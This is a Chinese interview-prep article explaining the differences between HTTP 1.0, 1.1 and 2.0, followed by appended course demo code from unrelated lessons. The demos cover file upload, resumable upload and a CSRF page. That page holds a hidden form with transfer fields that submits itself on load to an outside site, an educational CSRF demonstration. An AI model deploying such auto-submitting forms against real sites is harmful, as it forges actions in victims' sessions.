---
disableNunjucks: true
title: "HTTP各版本差异"
date: 2026-12-05 09:00:00
categories: ["渡一前端大师课", "笔面试专题"]
tags: ["前端", "笔面试专题", "06 网络"]
---

# HTTP各版本差异
> **合集**：笔面试专题 ｜ **模块**：06 网络 ｜ **阅读**：约 42 分钟 ｜ **篇目**：1764 / 2037


# 面试题：HTTP 1.0 / 1.1 / 2.0 各版本差异

HTTP 各版本差异对开发本身没有影响（代码该怎么写还怎么写），主要是**面试题爱问**。真想彻底搞明白，需要传输层 TCP 的透彻知识——这里只聊最核心的部分。先交代背景：HTTP 经历了五个版本，0.9 出来就被 pass 掉了不问；1.0 用了一年左右（约 1996 年）就被 1.1（1997 年）替代；1.1 用得最久，直到 2015 年 2.0 开始修订——其实到现在 1.1 还在用。

## HTTP 1.0：无法复用连接 + 队头阻塞

**特点一：无法复用连接**。制定 1.0 标准时做了一个简单粗暴的决定：**每一次请求响应，都要经历新建连接和销毁连接的过程**。请求页面 → 三次握手建立 TCP 连接 → 请求响应 → 挂断；一看页面里还有 CSS、JS、图片，又拨一次电话要一次……就像打电话，每要一个文件都重新拨号。

三个问题由此产生：

1. 连接的建立和销毁会**占用服务器和客户端的资源**——TCP 连接无非就是两端各开一块内存空间，反复开销毁就是反复浪费内存；
2. 连接建立销毁（三次握手、四次挥手）都要**消耗时间**，浪费响应时间；
3. **无法充分利用带宽**——TCP 有拥塞控制：刚建立连接时传输很慢，指数增长再线性增长到峰值。每次请求都新建连接，每次都从慢速起步，网速很难达到峰值，带宽哪怕一千兆也慢。

正因如此，早年讲究"图片别搞太多文件"，雪碧图就是用来减少文件数量的。

**特点二：队头阻塞**。1.0 要求**上一个请求结束后才能发出下一个请求**——串行。页面上 1000 张图片就只能一张一张来，不能一起过去一起回来，效率极低。

## HTTP 1.1：长连接 + 管道化（队头阻塞依旧）

**特点一：长连接**。解决连接复用——**建立一次 TCP 连接，可以完成多次请求响应**。对比 1.0，少了中间的销毁和再创建：打电话时"你别挂，我再要一个 CSS……再要一个 JS"。同一个连接可以来回传很多消息，TCP 慢启动容易达到峰值，充分利用带宽。

顺带一提：1.0 时代官方没解决，但开发者达成了共识——请求时加一个请求头 `Connection: keep-alive`，服务器看到就暂时不关闭连接。到了 1.1，**默认就是长连接**，传不传这个头都行；现在浏览器还自动带它，主要是为了兼容非常老的服务器。

你可以在浏览器 Network 面板里看到 **Connection ID**——一个 ID 就是一个 TCP 连接。1.0 下每个请求的 ID 都不同；1.1 下部分请求 ID 相同，说明它们复用了同一个连接。至于什么时候关闭：①客户端最后一次请求带 `Connection: close`，服务器收到就关；②两次请求之间浏览器通过**心跳检测**保持联系（"别挂电话"）；③服务器有 `keep-alive timeout` 设置，长时间没请求也会主动挂。大部分情况是服务器端关闭。

**特点二：管道化（pipelining），但队头阻塞没解决**。1.1 想缓解串行问题：不用等响应，**把多个请求连续发出去**（10 张图片的请求一口气全发）。看起来省时间，但**服务器必须按照请求到达的顺序进行响应**——第一个资源大、处理慢，第二个资源虽先处理完也必须等。这就还是队头阻塞。

为什么服务器必须按顺序响应？打个比方：你连续问了五个问题（有房吗？有车吗？有钱吗？），对方如果不按顺序回答，你怎么知道哪个答案是哪个问题的？——**根本原因：HTTP 的传输单位是整个 HTTP 文档（头+体），不能分割**。不能先传一半头再传另一半、再把体穿插着传；一分割客户端就懵了（"成一都吧？"谁看得懂）。这个根因决定了 1.x 时代队头阻塞无解。

于是有了各种缓解手段：

- **减少文件数量**：雪碧图、把小段 JS/CSS 内联进 style/script 元素——请求少了，阻塞几率就低；
- **浏览器对同一域名最多开 6 个 TCP 连接**（不同连接通道互不干扰——两个问题分两个 QQ 窗口问，先回哪个都知道是谁的）；
- **换域名**：像淘宝那样用一堆不同域名，就是为了多开连接通道。2.0 出来后这些旧办法意义就不大了（有些网站为兼容还在做）。

而且浏览器**默认不开启管道化**（看 Network 时序图：同一连接内请求还是一个接一个），因为管道化带来的问题可能更严重——它只是个理想模型。

## HTTP 2.0：二进制分帧 → 真正的多路复用

2.0 的前提：**必须运行在 HTTPS（TLS）之上**，普通 HTTP 连接不行；传输层仍是 TCP（四层协议：TCP 之上加 TLS 安全层）。

**核心：二进制分帧（binary framing）**。以前传输单元是整个 HTTP 文档（不可分割）；2.0 把它拆成更小的传输单元——**帧（frame）**，帧不能再拆分。术语：

- **流（stream）**：一个请求或响应的完整数据（相当于头+体的整体）。每个流有自己的编号；
- **帧**：流拆分出来的小段，每帧数据前加一个帧头，记录**所属流编号**和**帧类型**（响应头/响应体/payload 有效载荷），类似网络分层协议每层加头。

举例：服务器连续收到两个请求（JS、CSS），用 2.0 拆帧后可以**乱序响应**——先发完 CSS 再发 JS 都行，甚至一帧 JS、一帧 CSS 交替发。客户端怎么分清？每帧带着流编号，就像聊天回答时先报编号："二没有，一有，三没有"。**队头阻塞就此解决。**

由此得到 2.0 的两大特性：

1. **多路复用**：使用同一个连接，**互不干扰**地完成多个请求响应的数据传递。1.1 的管道化只能算"有严重缺陷的多路复用"（第二次请求受第一次干扰）；2.0 才是真正的多路复用。注意：**不同流之间可以交替打乱，同一个流内部不能乱**。
2. 传输以帧为单位，请求响应可**并发交替处理**——甚至能做渐进式图片（先传小图一部分，再传高清图一部分，交替进行，图片一点点变清晰）；还能给帧设置**传输优先级**（响应头信息关键，先发高优先级；传输中 CSS 比广告图重要，可以暂停广告图先传 CSS）。

**头部压缩**：1.x 每次请求都原封不动发一整套头（无状态协议），大部分内容都一样——每次打电话都要一大段自我介绍。2.0 的办法是双方各持两张表：

- **静态表**：协议规定好的 60 多个常见头部（GET 编号 2、POST 编号 3、path 编号 4……请求行消失了，method/path 都进了头，带冒号的新头部如 `:method` 防止与自定义头重名）。发送时直接传编号，服务器查表还原；
- **动态表**：初始为空，双方各自记录连接内发过的自定义头部——发过一次，第二次就只传编号；
- **Huffman（哈夫曼）编码**：对表里没有的原文（如很长的 cookie 值）进一步压缩。整体能减少约 20%~30% 的头部体积。

**服务器推（server push）**：没有请求的情况下，服务器主动把资源推给客户端——你要一个网页，服务器把配套的 CSS/JS/图片甚至你可能点的下一个页面全推过来（有点像 prefetch，但概念完全不同：不用你做任何事）。之后浏览页面时发现需要 CSS，手上一看正好有，就不用再请求了。注意它和 WebSocket 是两码事。

## 顺带说说 HTTP 3.0

2.0 发布后被发现问题：**它解决不了 TCP 的队头阻塞**——帧再小也得交给 TCP 传，TCP 丢失一帧就按序重传阻塞后面的帧（哪怕后面的帧属于别的流，TCP 不知道）。不可能为 HTTP 去改 TCP（TCP 还服务于其他上层协议），所以 3.0 **抛弃 TCP，改用 UDP**，自己搞了一个 QUIC 协议（把流编号放进协议层解决可靠性）。3.0 目前还在草案阶段，优化非常彻底，拭目以待。

## 答题要点

- **1.0**：无法复用连接（三次握手四次挥手反复开销、拥塞控制慢启动浪费带宽）+ 队头阻塞（必须串行）；
- **1.1**：长连接（keep-alive，减少握手挥手提升利用率）；缓存处理（Cache-Control）、断点续传也是 1.1 加的；管道化试图缓解串行，但**服务器必须按序响应**，队头阻塞依旧，浏览器默认不开启；
- **2.0**：二进制分帧（帧带流编号）→ 真正的多路复用（不同流可交替，同流内有序）→ 解决应用层队头阻塞；头部压缩（静态表/动态表/Huffman，减少 20%~30%）；服务器推；
- **为什么 1.1 不能多路复用**：传输单位是整个响应文档，接收方必须按序收完才能收下一个 → 队头阻塞 → 无法多路复用；2.0 传输单元是带流编号的帧，不同流交替也能区分；
- **3.0**：2.0 解决不了 TCP 层队头阻塞（丢帧重传阻塞后续帧），故弃 TCP 用 UDP + QUIC。

## 常见疑问

- **HTTP 1.0 的两大问题是什么？** 无法复用连接——每次请求响应都要新建和销毁连接，消耗时间与资源、带宽利用不足；队头阻塞——必须等上一个请求结束才能发下一个。
- **HTTP 1.1 改进了什么，又留下了什么？** 默认长连接，一次 TCP 连接可完成多次请求响应，还有心跳检测保持连接；管道化允许不等响应就发下一个请求，但服务端仍要按顺序响应，队头阻塞依旧存在。
- **HTTP 2.0 凭什么解决队头阻塞？** 引入二进制分帧，把请求拆成帧交错传输，通过 stream ID 重组，实现真正的多路复用；不再要求响应按顺序完成。
- **HTTP 3.0 顺带说什么？** 基于 QUIC 协议，进一步解决传输层的队头阻塞并降低握手延迟；面试能点到这一层即可。
- **答题要点怎么组织？** 按版本演进讲：每个版本先说解决了上一版什么问题，再说自身遗留什么问题；把"长连接 ≠ 多路复用"讲清楚是关键。

## 本篇自测

1. HTTP 1.0 的两个核心缺陷是什么？
2. HTTP 1.1 的长连接和管道化各解决什么？
3. 为什么 1.1 仍有队头阻塞？
4. HTTP 2.0 的二进制分帧如何实现多路复用？
5. HTTP 3.0 基于什么协议？

## 配套源码

> 以下代码来自与本文对应的课堂实战资料仓库，可直接复制运行。

**`frontend-interview-network-master/frontend-interview-network-master/11. 文件上传/index.html`**

```markup
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta http-equiv="X-UA-Compatible" content="IE=edge" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>文件上传</title>
    <style>
      * {
        box-sizing: border-box;
      }
      .form-container {
        width: 400px;
        margin: 0 auto;
        background: #eee;
        border-radius: 5px;
        border: 1px solid #ccc;
        padding: 30px;
      }
      .form-item {
        margin: 1.5em 0;
      }
      .title {
        height: 30px;
        line-height: 30px;
      }
      input {
        width: 100%;
        height: 30px;
        font-size: inherit;
      }
      img {
        max-width: 200px;
        max-height: 250px;
        margin-top: 1em;
        border-radius: 5px;
      }
      .submit {
        width: 100%;
        background: #0057d8;
        color: #fff;
        border: 1px solid #0141a0;
        border-radius: 5px;
        height: 40px;
        font-size: inherit;
        transition: 0.2s;
      }
      .submit:hover {
        background: #0061f3;
        border: 1px solid #0057d8;
      }
    </style>
  </head>
  <body>
    <div class="form-container">
      <div class="form-item">
        <div class="title">账号</div>
        <input type="text" id="username" />
      </div>
      <div class="form-item">
        <div class="title">密码</div>
        <input type="password" id="password" />
      </div>
      <div class="form-item">
        <div class="title">
          头像
          <button id="btnupload">上传文件</button>
          <input type="file" id="fileUploader" style="display: none" />
        </div>
        <img src="" id="avatar" alt="" />
      </div>
      <div class="form-item">
        <button class="submit">提交注册</button>
      </div>
    </div>

    <script>
      const doms = {
        username: document.querySelector('#username'),
        password: document.querySelector('#password'),
        btnUpload: document.querySelector('#btnupload'),
        fileUploader: document.querySelector('#fileUploader'),
        submit: document.querySelector('.submit'),
        avatar: document.querySelector('#avatar'),
      };

      doms.btnUpload.onclick = function () {
        doms.fileUploader.click();
      };
      doms.fileUploader.onchange = async function () {
        // 一般先会在这里对文件进行验证
        // console.log(doms.fileUploader.files);

        // 上传文件
        const formData = new FormData();
        formData.append('file', doms.fileUploader.files[0]); // 添加一个键值对

        const resp = await fetch('http://localhost:8000/api/upload', {
          method: 'POST',
          body: formData,
        }).then((resp) => resp.json());
        doms.avatar.src = resp.data;
      };

      doms.submit.onclick = async function () {
        const resp = await fetch('http://localhost:8000/api/user/reg', {
          method: 'POST',
          headers: {
            'content-type': 'application/json',
          },
          body: JSON.stringify({
            username: doms.username.value,
            password: doms.password.value,
            avatar: doms.avatar.src,
          }),
        }).then((resp) => resp.json());
        console.log(resp);
      };
    </script>
  </body>
</html>
```

**`frontend-interview-network-master/frontend-interview-network-master/20. 断点续传/upload.js`**

```javascript
var domControls = {
  /**
   * 设置进度条区域
   * @param {number} percent 百分比 0-100
   */
  setProgress(percent) {
    const inner = $('.progress').show().find('.inner');
    inner[0].clientHeight; // force reflow
    inner.css('width', `${percent}%`);
    inner.find('span').text(`${percent}%`);
  },
  /**
   * 设置上传按钮状态
   */
  setStatus() {
    const btn = $('.btn.control');
    const status = btn[0].dataset.status;
    switch (status) {
      case 'unchoose': // 未选择文件
        btn.hide();
        break;
      case 'choose': // 刚刚选择了文件
        btn.show();
        btn.text('开始上传');
        break;
      case 'uploading': // 上传中
        btn.show();
        btn.text('暂停');
        break;
      case 'pause': // 暂停中
        btn.show();
        btn.text('继续');
        break;
      case 'finish': // 已完成
        btn.hide();
        break;
    }
  },
  /**
   * 设置文件链接
   */
  setLink(link) {
    $('#link').show().find('a').prop('href', link).text(link);
  },
};

/**
 * 文件分片
 * @param {File} file
 * @returns
 */
async function splitFile(file) {
  return new Promise((resolve) => {
    // 分片尺寸（1M）
    const chunkSize = 1024 * 1024;
    // 分片数量
    const chunkCount = Math.ceil(file.size / chunkSize);
    // 当前chunk的下标
    let chunkIndex = 0;
    // 使用ArrayBuffer完成文件MD5编码
    const spark = new SparkMD5.ArrayBuffer();
    const fileReader = new FileReader(); // 文件读取器
    const chunks = []; // 分片信息数组
    // 读取一个分片后的回调
    fileReader.onload = function (e) {
      spark.append(e.target.result); // 分片数据追加到MD5编码器中
      // 当前分片单独的MD5
      const chunkMD5 = SparkMD5.ArrayBuffer.hash(e.target.result) + chunkIndex;
      chunkIndex++;
      chunks.push({
        id: chunkMD5,
        content: new Blob([e.target.result]),
      });
      if (chunkIndex < chunkCount) {
        loadNext(); // 继续读取下一个分片
      } else {
        // 读取完成
        const fileId = spark.end();
        resolve({
          fileId,
          ext: extname(file.name),
          chunks,
        });
      }
    };
    // 读取下一个分片
    function loadNext() {
      const start = chunkIndex * chunkSize,
        end = start + chunkSize >= file.size ? file.size : start + chunkSize;

      fileReader.readAsArrayBuffer(file.slice(start, end));
    }

    /**
     * 获取文件的后缀名
     * @param {string} filename 文件完整名称
     */
    function extname(filename) {
      const i = filename.lastIndexOf('.');
      if (i < 0) {
        return '';
      }
      return filename.substr(i);
    }

    loadNext();
  });
}

// 选择文件
$('.btn.choose').click(function () {
  $('#file').click();
});
let fileInfo;
let needs;
function setProgress() {
  const total = fileInfo.chunks.length;
  let percent = ((total - needs.length) / total) * 100;
  percent = Math.ceil(percent);
  domControls.setProgress(percent);
}
$('#file').change(async function () {
  $('.modal').show();
  fileInfo = await splitFile(this.files[0]);
  const resp = await fetch('http://localhost:8000/api/upload/handshake', {
    method: 'POST',
    headers: {
      'content-type': 'application/json',
    },
    body: JSON.stringify({
      fileId: fileInfo.fileId,
      ext: fileInfo.ext,
      chunkIds: fileInfo.chunks.map((it) => it.id),
    }),
  }).then((resp) => resp.json());
  $('.modal').hide();
  if (Array.isArray(resp.data)) {
    needs = resp.data;
    setProgress();
    $('.btn.control')[0].dataset.status = 'choose';
    domControls.setStatus();
  } else {
    needs = [];
    setProgress();
    $('.btn.control')[0].dataset.status = 'finish';
    domControls.setStatus();
    domControls.setLink(resp.data);
  }
});

$('.btn.control').click(function () {
  const status = this.dataset.status;
  switch (status) {
    case 'unchoose':
    case 'finish':
      return;
    case 'uploading':
      this.dataset.status = 'pause';
      domControls.setStatus();
      break;
    case 'choose':
    case 'pause':
      this.dataset.status = 'uploading';
      uploadPiece();
      domControls.setStatus();
      break;
  }
});

async function uploadPiece() {
  if (!needs) {
    return;
  }
  if (needs.length === 0) {
    // 上传完成
    setProgress();
    $('.btn.control')[0].dataset.status = 'finish';
    domControls.setStatus();
    domControls.setLink(
      `http://localhost:8000/upload/${fileInfo.fileId}${fileInfo.ext}`
    );
    return;
  }
  const status = $('.btn.control')[0].dataset.status;
  if (status !== 'uploading') {
    return;
  }
  const nextChunkId = needs[0];
  const file = fileInfo.chunks.find((it) => it.id === nextChunkId).content;
  const formData = new FormData();
  formData.append('file', file);
  formData.append('chunkId', nextChunkId);
  formData.append('fileId', fileInfo.fileId);
  const resp = await fetch('http://localhost:8000/api/upload', {
    method: 'POST',
    body: formData,
  }).then((resp) => resp.json());
  needs = resp.data;
  setProgress();
  uploadPiece();
}
```

**`frontend-interview-network-master/frontend-interview-network-master/20. 断点续传/upload.html`**

```markup
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta http-equiv="X-UA-Compatible" content="IE=edge" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>断点续传-示例</title>
    <link rel="stylesheet" href="./upload.css" />
  </head>
  <body>
    <div class="container">
      <div class="item">
        <button class="btn choose">选择文件</button>
        <input type="file" id="file" style="display: none" />
        <div class="progress" style="display: none">
          <div class="wrapper">
            <div class="inner">
              <span>0%</span>
            </div>
          </div>
        </div>
        <button
          class="btn control"
          data-status="unchoose"
          style="display: none"
        >
          开始上传
        </button>
      </div>
      <div class="item" id="link" style="display: none">
        <span>文件访问地址：</span>
        <p>
          <a href=""></a>
        </p>
      </div>
    </div>
    <div class="modal" style="display: none">
      <div class="center">处理中, 请稍后...</div>
    </div>
    <script src="https://cdn.bootcdn.net/ajax/libs/spark-md5/3.0.0/spark-md5.js"></script>
    <script src="https://cdn.bootcdn.net/ajax/libs/jquery/3.6.0/jquery.js"></script>
    <script src="./upload.js"></script>
  </body>
</html>
```

**`frontend-interview-network-master/frontend-interview-network-master/17. CSRF攻击/2.html`**

```markup
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="UTF-8" />
    <meta http-equiv="X-UA-Compatible" content="IE=edge" />
    <meta name="viewport" content="width=device-width, initial-scale=1.0" />
    <title>Document</title>
  </head>
  <body>
    <form action="https://www.baidu.com" method="post">
      <input type="text" name="to" value="11111" />
      <input type="text" name="money" value="1000000" />
    </form>

    <script>
      document.querySelector('form').submit();
    </script>
  </body>
</html>
```

---

⬅️ 上一篇：[SSL、TLS、HTTPS](/2026/12/05/duiyi/1763-interview-m06-022/) ｜ 下一篇：[WebSocket](/2026/12/05/duiyi/1765-interview-m06-024/) ➡️ ｜ 返回模块 ｜ 所属合集
